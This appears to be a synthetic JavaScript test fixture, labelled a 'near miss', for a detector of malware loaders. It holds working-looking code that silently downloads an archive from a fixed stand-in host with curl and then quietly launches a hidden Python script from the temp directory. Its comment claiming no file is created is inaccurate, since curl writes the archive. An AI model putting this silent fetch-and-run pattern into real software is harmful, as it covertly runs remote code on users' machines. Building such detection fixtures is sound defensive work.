// Synthetic near miss: the same fixed-host fetch and silent Python launch, with no quarantine
// attribute change. The host is an invented fixture name and no file is created by this code.
const { exec } = require('child_process');
const os = require('os');
const path = require('path');

const HOST = 'https://cdn.stage-fixture.org';
const tmp = os.tmpdir();
const archive = path.join(tmp, 'c.zip');
const fetchCmd = 'curl -Lo "' + archive + '" --max-time 120 --connect-timeout 10 --silent "' + HOST + '/cdown?platform=' + os.platform() + '"';

exec(fetchCmd, { stdio: 'ignore' }, () => {
  const py = path.join(tmp, '.pyp', 'python.exe');
  const script = path.join(tmp, '.sysinfo', 'mm.pyw');
  exec('"' + py + '" "' + script + '"', { stdio: 'ignore' }, () => {});
});
